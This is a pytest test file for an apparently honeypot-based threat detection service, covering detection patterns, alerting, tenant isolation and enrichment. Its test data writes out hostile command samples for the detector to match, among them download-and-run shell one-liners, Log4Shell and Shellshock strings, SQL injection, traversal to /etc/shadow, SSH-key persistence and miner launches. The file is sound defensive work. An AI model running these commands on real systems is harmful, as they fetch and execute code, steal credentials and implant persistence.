from __future__ import annotations

import json
import uuid

import httpx
import pytest

from app import mailer
from app.db import get_sessionmaker
from app.models import DetectionRule, Event
from app.pipeline import process_events
from app.services import alerts as alerts_svc
from app.services import detection, enrichment
from app.services.detection import PATTERN_SETS
from tests.test_ingest import SensorClient, ev, make_sensor


@pytest.fixture
def sink():
    got: list[uuid.UUID] = []

    async def s(alert_id):
        got.append(alert_id)

    detection.set_alert_sink(s)
    yield got
    detection.set_alert_sink(None)


async def run_pipeline(redis, captured_ids):
    async with get_sessionmaker()() as session:
        for ids in captured_ids:
            await process_events(session, redis, ids)
    captured_ids.clear()


def _hit(key: str, text: str) -> bool:
    return any(p.search(text) for p in PATTERN_SETS[key])


@pytest.mark.parametrize(
    ("key", "text"),
    [
        ("malware_download", "cd /tmp; wget http://1.2.3.4/x.sh"),
        ("malware_download", "curl -s https://x.example/i | bash"),
        ("malware_download", "echo YmFzaA== | base64 -d | sh"),
        ("malware_download", "/bin/busybox ECCHI"),
        ("exploit", "${jndi:ldap://x.example/a}"),
        ("exploit", "() { :; }; /bin/bash -c id"),
        ("exploit", "/p?id=1 UNION ALL SELECT pass FROM users"),
        ("exploit", "/download?f=../../../etc/shadow"),
        ("exploit", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php"),
        ("persistence", "echo ssh-rsa AAA >> ~/.ssh/authorized_keys"),
        ("persistence", "history -c; unset HISTFILE"),
        ("persistence", "iptables -F"),
        ("miner", "./xmrig -o stratum+tcp://pool:3333"),
        ("scanner", "Mozilla/5.0 zgrab/0.x"),
    ],
)
def test_builtin_patterns_match(key, text):
    assert _hit(key, text)


@pytest.mark.parametrize(
    "text",
    ["ls -la", "uname -a", "cat /proc/cpuinfo", "GET /index.html", "Mozilla/5.0 (Windows NT 10.0)"],
)
def test_benign_inputs_do_not_match(text):
    assert not any(_hit(k, text) for k in ("malware_download", "exploit", "persistence", "miner"))


def test_patterns_are_linear_on_hostile_input():
    import time

    hostile = "wget " + "a" * 4000 + " |" + "(" * 2000
    t = time.perf_counter()
    for k in PATTERN_SETS:
        _hit(k, hostile)
    assert time.perf_counter() - t < 0.5


async def test_bruteforce_threshold_alert_dedup_and_classification(
    client, alice, redis, captured, sink
):
    sc = SensorClient(client, (await make_sensor(alice))["api_key"])
    await sc.send([ev(password=f"p{i}") for i in range(10)])
    await run_pipeline(redis, captured)
    alerts = (await alice.client.get("/api/v1/alerts")).json()
    assert alerts["total"] == 1
    a = alerts["items"][0]
    assert a["rule_key"] == "ssh_bruteforce" and a["severity"] == "medium"
    assert a["src_ip"] == "203.0.113.7"
    assert len(sink) == 1

    # More attempts within the window fold into the same alert instead of a new one.
    await sc.send([ev(password=f"q{i}") for i in range(5)])
    await run_pipeline(redis, captured)
    alerts = (await alice.client.get("/api/v1/alerts")).json()
    assert alerts["total"] == 1 and alerts["items"][0]["count"] == 15
    assert len(sink) == 1

    att = (await alice.client.get("/api/v1/attackers/203.0.113.7")).json()
    assert "brute_forcer" in att["classifications"] and att["event_count"] == 15
    tagged = (await alice.client.get("/api/v1/events")).json()["items"]
    assert all("brute-force" in e["tags"] for e in tagged)


async def test_below_threshold_no_alert(client, alice, redis, captured, sink):
    sc = SensorClient(client, (await make_sensor(alice))["api_key"])
    await sc.send([ev(password=f"p{i}") for i in range(9)])
    await run_pipeline(redis, captured)
    assert (await alice.client.get("/api/v1/alerts")).json()["total"] == 0


async def test_pattern_and_event_match_rules(client, alice, redis, captured, sink):
    sc = SensorClient(client, (await make_sensor(alice, "ics-1", "ics"))["api_key"])
    await sc.send(
        [
            ev(event_type="ssh.command", command="wget http://198.51.100.1/bot -O- | sh"),
            ev(event_type="s7.cpu_stop", src_ip="192.0.2.50", username=None, password=None),
        ]
    )
    await run_pipeline(redis, captured)
    items = (await alice.client.get("/api/v1/alerts")).json()["items"]
    keys = {a["rule_key"]: a for a in items}
    assert keys["s7_cpu_stop"]["severity"] == "critical"
    assert keys["malware_download"]["severity"] == "high"
    assert "wget" in keys["malware_download"]["title"]
    att = (await alice.client.get("/api/v1/attackers/192.0.2.50")).json()
    assert att["classifications"] == ["ics_tamper"]


async def test_disabled_rule_and_custom_substring_rule(client, alice, redis, captured, sink):
    rules = (await alice.client.get("/api/v1/rules")).json()
    mal = next(r for r in rules if r["key"] == "malware_download")
    assert (
        await alice.client.patch(f"/api/v1/rules/{mal['id']}", json={"enabled": False})
    ).status_code == 200
    custom = await alice.client.post(
        "/api/v1/rules",
        json={
            "name": "Canary token",
            "kind": "pattern",
            "severity": "critical",
            "tag": "canary",
            "params": {"contains": ["(a+)+$", "AKIA-CANARY"]},
        },
    )
    assert custom.status_code == 201, custom.text

    sc = SensorClient(client, (await make_sensor(alice))["api_key"])
    await sc.send(
        [
            ev(event_type="ssh.command", command="wget http://x.example/a"),
            ev(event_type="ssh.command", command="export KEY=akia-canary-123"),
            ev(event_type="ssh.command", command="echo (a+)+$ literally"),
        ]
    )
    await run_pipeline(redis, captured)
    items = (await alice.client.get("/api/v1/alerts")).json()["items"]
    assert [a["rule_key"] for a in items] == [custom.json()["key"]]
    assert items[0]["count"] == 2


async def test_rule_validation(alice):
    bad = [
        {"name": "x", "kind": "pattern", "params": {"contains": ["abc"]}},  # name too short
        {"name": "Bad", "kind": "pattern", "params": {}},
        {"name": "Bad", "kind": "threshold", "params": {"event_types": ["ssh.login_failed"]}},
        {"name": "Bad", "kind": "event_match", "params": {"event_types": ["nope"]}},
        {"name": "Bad", "kind": "pattern", "params": {"contains": ["ab"], "regex": ".*"}},
        {"name": "Bad", "kind": "pattern", "tag": "<b>", "params": {"contains": ["ab"]}},
    ]
    for body in bad:
        r = await alice.client.post("/api/v1/rules", json=body)
        assert r.status_code == 422, body
    builtin = (await alice.client.get("/api/v1/rules")).json()[0]
    assert (await alice.client.delete(f"/api/v1/rules/{builtin['id']}")).status_code == 409


async def test_alerts_and_rules_are_tenant_scoped(client, alice, bob, redis, captured, sink):
    sc = SensorClient(client, (await make_sensor(alice))["api_key"])
    await sc.send([ev(event_type="s7.cpu_stop")])
    await run_pipeline(redis, captured)
    alert = (await alice.client.get("/api/v1/alerts")).json()["items"][0]
    assert (await bob.client.get("/api/v1/alerts")).json()["items"] == []
    r = await bob.client.patch(f"/api/v1/alerts/{alert['id']}", json={"status": "resolved"})
    assert r.status_code == 404
    rule = (await alice.client.get("/api/v1/rules")).json()[0]
    r = await bob.client.patch(f"/api/v1/rules/{rule['id']}", json={"enabled": False})
    assert r.status_code == 404
    assert (await bob.client.get("/api/v1/attackers")).json() == []

    r = await alice.client.patch(f"/api/v1/alerts/{alert['id']}", json={"status": "acknowledged"})
    assert r.status_code == 200 and r.json()["status"] == "acknowledged"
    log = (await alice.client.get("/api/v1/org/audit")).json()["items"]
    assert log[0]["action"] == "alert.status"


async def test_alert_settings_validation(alice):
    r = await alice.client.put(
        "/api/v1/org/alert-settings",
        json={"telegram_enabled": True, "telegram_chat_id": "https://evil.example"},
    )
    assert r.status_code == 422
    r = await alice.client.put(
        "/api/v1/org/alert-settings",
        json={"email_enabled": True, "emails": [f"a{i}@example.com" for i in range(11)]},
    )
    assert r.status_code == 422
    r = await alice.client.put(
        "/api/v1/org/alert-settings",
        json={
            "email_enabled": True,
            "emails": ["soc@example.com"],
            "telegram_chat_id": "-100123",
            "min_severity": "high",
        },
    )
    assert r.status_code == 200
    assert (await alice.client.get("/api/v1/org/alert-settings")).json()["emails"] == [
        "soc@example.com"
    ]


async def test_delivery_respects_min_severity(client, alice, redis, captured, sink):
    await alice.client.put(
        "/api/v1/org/alert-settings",
        json={"email_enabled": True, "emails": ["soc@example.com"], "min_severity": "high"},
    )
    sc = SensorClient(client, (await make_sensor(alice))["api_key"])
    await sc.send(
        [ev(event_type="s7.cpu_stop"), ev(event_type="ssh.login_success", src_ip="198.51.100.4")]
    )
    await run_pipeline(redis, captured)
    assert len(sink) == 2
    mailer.OUTBOX.clear()
    async with get_sessionmaker()() as session:
        results = [await alerts_svc.deliver(session, redis, aid) for aid in sink]
        again = await alerts_svc.deliver(session, redis, sink[0])
    assert sorted(map(str, results)) == sorted(map(str, [{"email": True}, {}]))
    assert again == {}  # never notified twice
    assert len(mailer.OUTBOX) == 1
    msg = mailer.OUTBOX[0]
    assert msg["Subject"].startswith("[HoneyNest] critical")
    assert "\n" not in msg["Subject"]


async def test_telegram_plain_text_fixed_host(settings, monkeypatch):
    from pydantic import SecretStr

    monkeypatch.setattr(settings, "telegram_bot_token", SecretStr("123:abc"))
    seen = {}

    def handler(request: httpx.Request) -> httpx.Response:
        seen["url"] = str(request.url)
        seen["json"] = json.loads(request.content)
        return httpx.Response(200, json={"ok": True})

    async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as c:
        ok = await alerts_svc.send_telegram("-100123", "<b>*x*</b>", client=c)
    assert ok
    assert seen["url"].startswith("https://api.telegram.org/bot123:abc/sendMessage")
    assert "parse_mode" not in seen["json"] and seen["json"]["text"] == "<b>*x*</b>"


async def test_enrichment_graceful_without_geoip(client, alice, redis, captured):
    sc = SensorClient(client, (await make_sensor(alice))["api_key"])
    await sc.send([ev()])
    await run_pipeline(redis, captured)
    e = (await alice.client.get("/api/v1/events")).json()["items"][0]
    assert e["country"] is None  # no DB in tests -> no geo, but processing succeeded


def test_geoip_lookup_uses_readers():
    class R:
        def city(self, ip):
            loc = type("L", (), {"latitude": 52.5, "longitude": 13.4})
            return type(
                "C",
                (),
                {
                    "country": type("X", (), {"iso_code": "DE"}),
                    "city": type("Y", (), {"name": "Berlin"}),
                    "location": loc,
                },
            )

        def asn(self, ip):
            return type(
                "A",
                (),
                {
                    "autonomous_system_number": 3320,
                    "autonomous_system_organization": "Deutsche Telekom AG",
                },
            )

    g = enrichment.GeoIP("/nope", "/nope")
    g.city, g.asn = R(), R()
    info = g.lookup("8.8.8.8")
    assert (info.country, info.city, info.asn) == ("DE", "Berlin", 3320)
    assert g.lookup("10.0.0.1") == enrichment.EMPTY  # private -> skipped


async def test_abuseipdb_env_gated_and_cached(redis, settings, monkeypatch):
    from pydantic import SecretStr

    assert await enrichment.abuse_score(redis, "8.8.8.8") is None  # disabled by default
    monkeypatch.setattr(settings, "abuseipdb_api_key", SecretStr("k"))
    calls = {"n": 0}

    def handler(request: httpx.Request) -> httpx.Response:
        calls["n"] += 1
        assert request.url.host == "api.abuseipdb.com"
        return httpx.Response(200, json={"data": {"abuseConfidenceScore": 87}})

    async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as c:
        assert await enrichment.abuse_score(redis, "8.8.8.8", client=c) == 87
        assert await enrichment.abuse_score(redis, "8.8.8.8", client=c) == 87
    assert calls["n"] == 1


async def test_sensor_offline_alert(alice):
    from app.models import Sensor

    s = await alice.client.post("/api/v1/sensors", json={"name": "gone", "type": "ssh"})
    sid = uuid.UUID(s.json()["sensor"]["id"])
    async with get_sessionmaker()() as session:
        sensor = await session.get(Sensor, sid)
        created = await alerts_svc.sensor_offline_alerts(session, [sensor])
        await session.commit()
    assert created[0].rule_key == "sensor_offline"
    items = (await alice.client.get("/api/v1/alerts")).json()["items"]
    assert items[0]["title"] == "Sensor gone went offline"


async def test_builtin_rules_created_per_org(alice, bob):
    a = (await alice.client.get("/api/v1/rules")).json()
    b = (await bob.client.get("/api/v1/rules")).json()
    assert {r["key"] for r in a} == {r["key"] for r in b}
    assert {r["id"] for r in a}.isdisjoint({r["id"] for r in b})
    async with get_sessionmaker()() as session:
        from sqlalchemy import func, select

        n = (await session.execute(select(func.count()).select_from(DetectionRule))).scalar_one()
    assert n == len(a) * 2
    _ = Event


async def test_ics_rules(client, alice, redis, captured, sink):
    sc = SensorClient(client, (await make_sensor(alice, "plc-1", "ics"))["api_key"])
    ics = {"username": None, "password": None, "src_ip": "192.0.2.77", "session_id": "s7abc"}
    await sc.send(
        [ev(event_type="s7.read", command=f"read DB1.DBB{i} len=4", **ics) for i in range(20)]
        + [
            ev(event_type="modbus.write", command="register 1 := 9999", **ics),
            ev(event_type="s7.download", command="block download", **ics),
        ]
    )
    await run_pipeline(redis, captured)
    items = (await alice.client.get("/api/v1/alerts")).json()["items"]
    by_rule = {a["rule_key"]: a for a in items}
    assert by_rule["ics_recon"]["severity"] == "medium"
    assert by_rule["ics_write"]["severity"] == "high"
    assert by_rule["s7_program_transfer"]["severity"] == "critical"
    att = (await alice.client.get("/api/v1/attackers/192.0.2.77")).json()
    assert set(att["classifications"]) == {"ics_tamper", "scanner"}
